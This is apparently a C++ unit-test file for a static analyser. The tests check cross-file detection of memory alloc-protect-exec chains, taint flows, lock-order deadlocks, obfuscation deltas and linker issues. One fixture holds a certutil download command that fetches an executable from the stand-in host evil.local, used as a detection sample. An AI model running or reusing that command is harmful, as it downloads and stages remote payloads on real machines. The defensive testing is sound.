#include "test_helpers.h"
#include "traceql_analysis/taint_tracker.h"
#include "traceql_base/traceql_config.h"
#include "traceql_patterns/project_aggregator.h"

#include <filesystem>
#include <fstream>
#include <gtest/gtest.h>
#include <string>
#include <vector>

namespace traceql::test {

    TEST(ProjectAggregatorTest, MergesMultiTuPatternsAndDetectsCrossTuChains) {
        const std::filesystem::path temp_dir = std::filesystem::temp_directory_path() / "crd_project_aggregator_test";
        std::filesystem::create_directories(temp_dir);
        const std::filesystem::path tu_a_path = temp_dir / "tu_a.json";
        const std::filesystem::path tu_b_path = temp_dir / "tu_b.json";

        {
            CallPatternCollector tu_a;
            CallPatternRecord alloc_rec;
            alloc_rec.caller_function = "allocStep";
            alloc_rec.symbol = "VirtualAlloc";
            alloc_rec.library = "kernel32.dll";
            alloc_rec.kind = "call";
            alloc_rec.behavior_category = "MemoryAllocation";
            alloc_rec.behavior_tags = {"virtual_memory_allocation"};
            alloc_rec.risk_score = 45;
            tu_a.add(std::move(alloc_rec));
            ASSERT_TRUE(tu_a.writeJsonFile(tu_a_path.string()));
        }

        {
            CallPatternCollector tu_b;
            CallPatternRecord protect_rec;
            protect_rec.caller_function = "protectStep";
            protect_rec.symbol = "VirtualProtect";
            protect_rec.library = "kernel32.dll";
            protect_rec.kind = "call";
            protect_rec.behavior_category = "MemoryProtection";
            protect_rec.behavior_tags = {"memory_protection", "rwx_violation"};
            protect_rec.risk_score = 86;
            tu_b.add(std::move(protect_rec));

            CallPatternRecord call_alloc;
            call_alloc.caller_function = "mainRunner";
            call_alloc.symbol = "allocStep";
            call_alloc.kind = "call";
            call_alloc.risk_score = 10;
            tu_b.add(std::move(call_alloc));

            CallPatternRecord call_protect;
            call_protect.caller_function = "mainRunner";
            call_protect.symbol = "protectStep";
            call_protect.kind = "call";
            call_protect.is_intra_tu_call = true;
            call_protect.risk_score = 10;
            tu_b.add(std::move(call_protect));

            CallPatternRecord call_exec;
            call_exec.caller_function = "mainRunner";
            call_exec.symbol = "fn_ptr";
            call_exec.kind = "indirect";
            call_exec.is_indirect_call = true;
            call_exec.behavior_category = "IndirectCall";
            call_exec.behavior_tags = {"indirect_call"};
            call_exec.risk_score = 55;
            tu_b.add(std::move(call_exec));

            ASSERT_TRUE(tu_b.writeJsonFile(tu_b_path.string()));
        }

        ProjectAggregator aggregator;
        ASSERT_TRUE(aggregator.loadPatternJsonFile(tu_a_path.string()));
        ASSERT_TRUE(aggregator.loadPatternJsonFile(tu_b_path.string()));

        const CallPatternCollector merged = aggregator.buildMergedCollector();
        const auto seqs = merged.buildSequences();
        const FunctionCallSequence *main_seq = nullptr;
        for (const auto &s : seqs) {
            if (s.caller_function == "mainRunner") {
                main_seq = &s;
                break;
            }
        }
        ASSERT_NE(main_seq, nullptr);
        EXPECT_TRUE(hasTag(main_seq->detected_chains, "alloc_protect_exec_chain"));
        EXPECT_TRUE(hasTag(main_seq->transitive_callees, "allocStep"));
        EXPECT_TRUE(hasTag(main_seq->transitive_callees, "protectStep"));

        std::error_code ec;
        std::filesystem::remove_all(temp_dir, ec);
    }


    TEST(TaintTrackerTest, FunctionSummaryTableRecordsAndPropagatesInterproceduralTaint) {
        FunctionSummaryTable table;
        EXPECT_EQ(table.size(), 0u);
        EXPECT_EQ(table.findSummary("helperAlloc"), nullptr);

        FunctionTaintSummary alloc_summary;
        alloc_summary.return_taint_mask = static_cast<uint32_t>(TaintKind::MemoryAlloc);
        alloc_summary.origin_symbol = "VirtualAlloc";
        table.recordSummary("helperAlloc", std::move(alloc_summary));

        FunctionTaintSummary copy_summary;
        copy_summary.param_to_return = {0};
        copy_summary.origin_symbol = "helperCopy";
        table.recordSummary("helperCopy", std::move(copy_summary));

        FunctionTaintSummary exec_summary;
        exec_summary.param_sinks = {0};
        exec_summary.origin_symbol = "VirtualProtect";
        table.recordSummary("helperExec", std::move(exec_summary));

        EXPECT_EQ(table.size(), 3u);
        EXPECT_EQ(table.findSummary("missingHelper"), nullptr);

        const FunctionTaintSummary *alloc_found = table.findSummary("helperAlloc");
        ASSERT_NE(alloc_found, nullptr);
        EXPECT_NE(alloc_found->return_taint_mask & TaintKind::MemoryAlloc, 0u);
        EXPECT_EQ(alloc_found->origin_symbol, "VirtualAlloc");

        const FunctionTaintSummary *copy_found = table.findSummary("helperCopy");
        ASSERT_NE(copy_found, nullptr);
        ASSERT_EQ(copy_found->param_to_return.size(), 1u);
        EXPECT_EQ(copy_found->param_to_return[0], 0u);

        const FunctionTaintSummary *exec_found = table.findSummary("helperExec");
        ASSERT_NE(exec_found, nullptr);
        ASSERT_EQ(exec_found->param_sinks.size(), 1u);
        EXPECT_EQ(exec_found->param_sinks[0], 0u);

        // Propagate inter-procedural summary taint through TaintTracker.
        TaintTracker tracker;
        constexpr uintptr_t kAllocBuf = 0x3001;
        constexpr uintptr_t kForwardedBuf = 0x3002;

        if ((alloc_found->return_taint_mask & TaintKind::MemoryAlloc) != 0u) {
            tracker.addTaint(kAllocBuf, TaintKind::MemoryAlloc, alloc_found->origin_symbol);
        }
        EXPECT_TRUE(tracker.hasTaint(kAllocBuf, TaintKind::MemoryAlloc));

        // Propagate parameter 0 -> return value using helperCopy's summary.
        if (!copy_found->param_to_return.empty() && copy_found->param_to_return[0] == 0u) {
            tracker.assignAlias(kForwardedBuf, kAllocBuf, copy_found->origin_symbol);
        }
        EXPECT_TRUE(tracker.hasTaint(kForwardedBuf, TaintKind::MemoryAlloc));
        EXPECT_EQ(tracker.getTaint(kForwardedBuf).origin_symbol, "VirtualAlloc");

        // Flow into helperExec's parameter sink 0 triggers executable protection taint.
        if (!exec_found->param_sinks.empty() && exec_found->param_sinks[0] == 0u && tracker.isTainted(kForwardedBuf)) {
            tracker.addTaint(kForwardedBuf, TaintKind::ExecProtect, exec_found->origin_symbol);
        }
        EXPECT_TRUE(tracker.hasTaintedExecFlow(kForwardedBuf));

        table.clear();
        EXPECT_EQ(table.size(), 0u);
        EXPECT_EQ(table.findSummary("helperAlloc"), nullptr);
    }

    TEST(ProjectAggregatorTest, CrossTuTaintSummaryPropagatesAcrossTranslationUnits) {
        // TU A: defines helperAlloc with return_taint_mask = MemoryAlloc (1) and origin_symbol = "VirtualAlloc"
        const std::string tu_a_json = R"({
      "calls": [
        {
          "caller": "helperAlloc",
          "symbol": "VirtualAlloc",
          "library": "kernel32.dll",
          "kind": "call",
          "behavior_category": "MemoryAllocation",
          "behavior_tags": ["virtual_memory_allocation"],
          "risk_score": 25
        }
      ],
      "taint_summaries": [
        {
          "function": "helperAlloc",
          "return_taint_mask": 1,
          "origin_symbol": "VirtualAlloc",
          "param_sinks": [],
          "param_to_return": [],
          "param_to_param": []
        }
      ]
    })";

        // TU B: defines helperExec with param_sinks = [0]
        const std::string tu_b_json = R"({
      "calls": [
        {
          "caller": "helperExec",
          "symbol": "VirtualProtect",
          "library": "kernel32.dll",
          "kind": "call",
          "behavior_category": "MemoryProtection",
          "behavior_tags": ["rwx_protection"],
          "risk_score": 30
        }
      ],
      "taint_summaries": [
        {
          "function": "helperExec",
          "return_taint_mask": 0,
          "origin_symbol": "VirtualProtect",
          "param_sinks": [0],
          "param_to_return": [],
          "param_to_param": []
        }
      ]
    })";

        // TU C: dispatch calls helperAlloc then helperExec
        const std::string tu_c_json = R"({
      "calls": [
        {
          "caller": "dispatch",
          "symbol": "helperAlloc",
          "kind": "call",
          "behavior_category": "Benign",
          "risk_score": 0
        },
        {
          "caller": "dispatch",
          "symbol": "helperExec",
          "kind": "call",
          "behavior_category": "Benign",
          "risk_score": 0
        }
      ]
    })";

        ProjectAggregator aggregator;
        ASSERT_TRUE(aggregator.loadPatternJsonContent(tu_a_json));
        ASSERT_TRUE(aggregator.loadPatternJsonContent(tu_b_json));
        ASSERT_TRUE(aggregator.loadPatternJsonContent(tu_c_json));

        EXPECT_EQ(aggregator.summaryTable().size(), 2u);
        ASSERT_NE(aggregator.summaryTable().findSummary("helperAlloc"), nullptr);
        ASSERT_NE(aggregator.summaryTable().findSummary("helperExec"), nullptr);

        const CallPatternCollector merged = aggregator.buildMergedCollector();
        bool found_tainted_sink = false;
        for (const auto &rec : merged.records()) {
            if (rec.caller_function == "dispatch" && rec.symbol == "helperExec") {
                EXPECT_TRUE(rec.tainted_exec_flow);
                EXPECT_TRUE(rec.is_intra_tu_call);
                EXPECT_TRUE(hasTag(rec.behavior_tags, "cross_tu_taint_summary"));
                EXPECT_FALSE(rec.behavior_category.empty());
                found_tainted_sink = true;
            }
        }
        EXPECT_TRUE(found_tainted_sink);

        const std::string merged_json = aggregator.toMergedPatternsJson();
        EXPECT_NE(merged_json.find("\"taint_summaries\""), std::string::npos);
        EXPECT_NE(merged_json.find("\"helperAlloc\""), std::string::npos);
        EXPECT_NE(merged_json.find("\"helperExec\""), std::string::npos);

        const auto findings = aggregator.analyzeProjectFindings("windows", 40, 6.8);
        bool found_dispatch_finding = false;
        for (const auto &f : findings) {
            if (f.caller == "dispatch" && f.risk_score >= 40u) {
                found_dispatch_finding = true;
                break;
            }
        }
        EXPECT_TRUE(found_dispatch_finding);
    }


    TEST(ProjectAggregatorWave2ATest, CrossTuLockOrderInversionEmitsDeadlockFinding) {
        const std::string tu1 = R"({
      "calls": [
        {
          "caller": "workerA",
          "symbol": "pthread_mutex_lock",
          "kind": "call",
          "file": "tu1.cpp",
          "line": 12,
          "lock_held_prev": "mu_alpha",
          "lock_name": "mu_beta"
        }
      ]
    })";
        const std::string tu2 = R"({
      "calls": [
        {
          "caller": "workerB",
          "symbol": "pthread_mutex_lock",
          "kind": "call",
          "file": "tu2.cpp",
          "line": 27,
          "lock_held_prev": "mu_beta",
          "lock_name": "mu_alpha"
        }
      ]
    })";

        ProjectAggregator aggregator;
        ASSERT_TRUE(aggregator.loadPatternJsonContent(tu1));
        ASSERT_TRUE(aggregator.loadPatternJsonContent(tu2));

        const auto findings = aggregator.analyzeProjectFindings("linux", 40, 6.8, nullptr);
        bool found_deadlock = false;
        for (const auto &f : findings) {
            if (f.rule_id == "concurrency/lock-order-deadlock" && f.risk_score >= 75) {
                found_deadlock = true;
                break;
            }
        }
        EXPECT_TRUE(found_deadlock);
    }

    TEST(ProjectAggregatorWave2ATest, DifferentialAstVsIrDeltaTriggersObfuscationFinding) {
        const std::filesystem::path datasets_dir =
            std::filesystem::path(__FILE__).parent_path().parent_path() / "datasets";
        ASSERT_TRUE(std::filesystem::exists(datasets_dir));

        DatasetLoader loader;
        ASSERT_GT(loader.loadDirectory(datasets_dir.string()), 0u);

        const std::string ast_json = R"({
      "calls": [
        {
          "caller": "benignHelper",
          "symbol": "puts",
          "kind": "call",
          "file": "app.cpp",
          "line": 10,
          "arg_literals": ["hello world"]
        }
      ]
    })";
        const std::string ir_json = R"({
      "calls": [
        {
          "caller": "decodeStage",
          "symbol": "ir_folded_string",
          "kind": "ir_folded_string",
          "file": "app.cpp",
          "line": 20,
          "risk_score": 45,
          "arg_literals": ["certutil.exe -urlcache -split -f http://evil.local/p.exe"]
        },
        {
          "caller": "dispatchHidden",
          "symbol": "VirtualProtect",
          "kind": "ir_resolved_indirect_call",
          "is_indirect_call": true,
          "file": "app.cpp",
          "line": 30,
          "risk_score": 60
        }
      ]
    })";

        ProjectAggregator aggregator;
        ASSERT_TRUE(aggregator.loadPatternJsonContent(ast_json));
        ASSERT_TRUE(aggregator.loadPatternJsonContent(ir_json));

        const auto findings = aggregator.analyzeProjectFindings("windows", 40, 6.8, &loader);
        bool found_folded_delta = false;
        bool found_indirect_delta = false;
        for (const auto &f : findings) {
            if (f.rule_id == "security/diff-obfuscation" && f.risk_score >= 80) {
                if (f.caller == "decodeStage") {
                    found_folded_delta = true;
                }
                if (f.caller == "dispatchHidden") {
                    found_indirect_delta = true;
                }
            }
        }
        EXPECT_TRUE(found_folded_delta);
        EXPECT_TRUE(found_indirect_delta);
    }

    TEST(ProjectAggregatorWave2ATest, PathVisualizationEmitsMermaidAndDot) {
        const std::string json = R"({
      "calls": [
        {
          "caller": "allocStage",
          "symbol": "VirtualAlloc",
          "kind": "call",
          "behavior_category": "MemoryAllocation",
          "risk_score": 60
        },
        {
          "caller": "allocStage",
          "symbol": "memcpy",
          "kind": "call",
          "behavior_category": "MemoryProtection",
          "risk_score": 65
        },
        {
          "caller": "lockWorker",
          "symbol": "pthread_mutex_lock",
          "kind": "call",
          "lock_held_prev": "mu_a",
          "lock_name": "mu_b"
        }
      ]
    })";

        ProjectAggregator aggregator;
        ASSERT_TRUE(aggregator.loadPatternJsonContent(json));

        const std::string mmd = aggregator.toMermaidFlowchart();
        EXPECT_NE(mmd.find("flowchart LR"), std::string::npos);
        EXPECT_NE(mmd.find("-->|tainted|"), std::string::npos);
        EXPECT_NE(mmd.find("-.->|lock|"), std::string::npos);

        const std::string dot = aggregator.toGraphvizDot();
        EXPECT_NE(dot.find("digraph TraceQL"), std::string::npos);
        EXPECT_NE(dot.find("label=\"tainted\""), std::string::npos);
        EXPECT_NE(dot.find("label=\"lock\""), std::string::npos);
    }

    TEST(CrossTuAuditTest, GeneratedPathDetection) {
        EXPECT_TRUE(TraceqlConfig::isGeneratedPath("/proj/build/generated/foo.cpp", "/proj/build"));
        EXPECT_TRUE(TraceqlConfig::isGeneratedPath("/proj/CMakeFiles/app.dir/test.cpp"));
        EXPECT_TRUE(TraceqlConfig::isGeneratedPath("/proj/app_autogen/mocs_compilation.cpp"));
        EXPECT_TRUE(TraceqlConfig::isGeneratedPath("/proj/src/moc_widget.cpp"));
        EXPECT_TRUE(TraceqlConfig::isGeneratedPath("/proj/proto/msg.pb.cc"));
        EXPECT_TRUE(TraceqlConfig::isGeneratedPath("/proj/proto/msg.grpc.pb.h"));
        EXPECT_FALSE(TraceqlConfig::isGeneratedPath("/proj/src/engine.cpp", "/proj/build"));
        EXPECT_FALSE(TraceqlConfig::isGeneratedPath("/proj/builder/engine.cpp", "/proj/build"));
    }

    TEST(CrossTuAuditTest, FixItDeduplicationAndConflictRejection) {
        const std::filesystem::path tmp = std::filesystem::temp_directory_path() / "traceql_fixit_dedup.h";
        {
            std::ofstream ofs(tmp, std::ios::binary | std::ios::trunc);
            ofs << "int foo = 1; int bar = 2;\n";
        }
        const std::string alt_path = (tmp.parent_path() / "." / tmp.filename()).string();
        ProgramReport report;
        PerfFinding pf;
        pf.fixits.push_back({tmp.string(), 1, "foo = 1", "foo = 10", "r1"});
        pf.fixits.push_back({alt_path, 1, "foo = 1", "foo = 10", "r1"});
        pf.fixits.push_back({tmp.string(), 1, "foo = 1", "foo = 99", "r2"}); // overlapping conflict
        pf.fixits.push_back({tmp.string(), 1, "bar = 2", "bar = 20", "r3"}); // non-overlapping
        report.perf_findings.push_back(std::move(pf));

        const size_t applied = PerfAnalyzer::applyFixIts(report);
        EXPECT_EQ(applied, 2u);

        std::ifstream ifs(tmp);
        std::string line;
        std::getline(ifs, line);
        EXPECT_EQ(line, "int foo = 10; int bar = 20;");
        std::filesystem::remove(tmp);
    }

    TEST(CrossTuAuditTest, DetectsOdrStructLayoutMismatch) {
        const char *tu1 = R"({
          "struct_layouts": [
            {"name": "SharedCfg", "size_bytes": 16, "align_bytes": 8, "padding_bytes": 0, "cache_lines": 1, "field_count": 2, "file": "cfg.h", "line": 4}
          ]
        })";
        const char *tu2 = R"({
          "struct_layouts": [
            {"name": "SharedCfg", "size_bytes": 24, "align_bytes": 8, "padding_bytes": 4, "cache_lines": 1, "field_count": 3, "file": "cfg.h", "line": 4}
          ]
        })";
        ProjectAggregator agg;
        ASSERT_TRUE(agg.loadPatternJsonContent(tu1));
        ASSERT_TRUE(agg.loadPatternJsonContent(tu2));
        const ProgramReport report = agg.buildProgramReport("odr_test");
        bool found = false;
        for (const PerfFinding &pf : report.perf_findings) {
            if (pf.rule_id == "odr/struct-layout-mismatch" && pf.function_or_type == "SharedCfg") {
                found = true;
            }
        }
        EXPECT_TRUE(found);
    }

    TEST(CrossTuAuditTest, DetectsSiofAndUnusedExportedSymbol) {
        const char *tu1 = R"({
          "global_ctors": [
            {"tu": "a.cpp", "ctor": "_GLOBAL__sub_I_a", "priority": 65535, "file": "a.cpp", "line": 5, "defined_globals": ["g_a"], "used_globals": ["g_b"]}
          ],
          "exported_symbols": ["used_fn", "dead_fn"],
          "referenced_symbols": ["helper_fn"]
        })";
        const char *tu2 = R"({
          "global_ctors": [
            {"tu": "b.cpp", "ctor": "_GLOBAL__sub_I_b", "priority": 65535, "file": "b.cpp", "line": 7, "defined_globals": ["g_b"], "used_globals": []}
          ],
          "exported_symbols": ["helper_fn"],
          "referenced_symbols": ["used_fn"]
        })";
        ProjectAggregator agg;
        ASSERT_TRUE(agg.loadPatternJsonContent(tu1));
        ASSERT_TRUE(agg.loadPatternJsonContent(tu2));
        const ProgramReport report = agg.buildProgramReport("siof_test");
        bool found_siof = false;
        bool found_dead = false;
        bool false_dead_used = false;
        for (const PerfFinding &pf : report.perf_findings) {
            if (pf.rule_id == "linker/static-init-order-fiasco" && pf.function_or_type == "g_b") {
                found_siof = true;
            }
            if (pf.rule_id == "cross-tu/unused-symbol" && pf.function_or_type == "dead_fn") {
                found_dead = true;
            }
            if (pf.rule_id == "cross-tu/unused-symbol" && pf.function_or_type == "used_fn") {
                false_dead_used = true;
            }
        }
        EXPECT_TRUE(found_siof);
        EXPECT_TRUE(found_dead);
        EXPECT_FALSE(false_dead_used);
    }

    TEST(CrossTuAuditTest, DetectsRecursionCycleAndWorstCaseStackDepth) {
        const char *tu1 = R"({
          "calls": [
            {"caller": "entry", "symbol": "heavy_a", "is_intra_tu_call": true},
            {"caller": "heavy_a", "symbol": "heavy_b", "is_intra_tu_call": true}
          ],
          "function_metrics": [
            {"name": "entry", "max_stack_alloca_bytes": 1024},
            {"name": "heavy_a", "max_stack_alloca_bytes": 40000}
          ]
        })";
        const char *tu2 = R"({
          "calls": [
            {"caller": "heavy_b", "symbol": "heavy_a", "is_intra_tu_call": true}
          ],
          "function_metrics": [
            {"name": "heavy_b", "max_stack_alloca_bytes": 40000}
          ]
        })";
        ProjectAggregator agg;
        ASSERT_TRUE(agg.loadPatternJsonContent(tu1));
        ASSERT_TRUE(agg.loadPatternJsonContent(tu2));
        const ProgramReport report = agg.buildProgramReport("stack_cycle_test");
        bool found_cycle = false;
        bool found_stack = false;
        for (const PerfFinding &pf : report.perf_findings) {
            if (pf.rule_id == "call-graph/recursion-cycle") {
                found_cycle = true;
            }
            if (pf.rule_id == "perf/worst-case-stack-depth") {
                found_stack = true;
            }
        }
        EXPECT_TRUE(found_cycle);
        EXPECT_TRUE(found_stack);
    }


} // namespace traceql::test
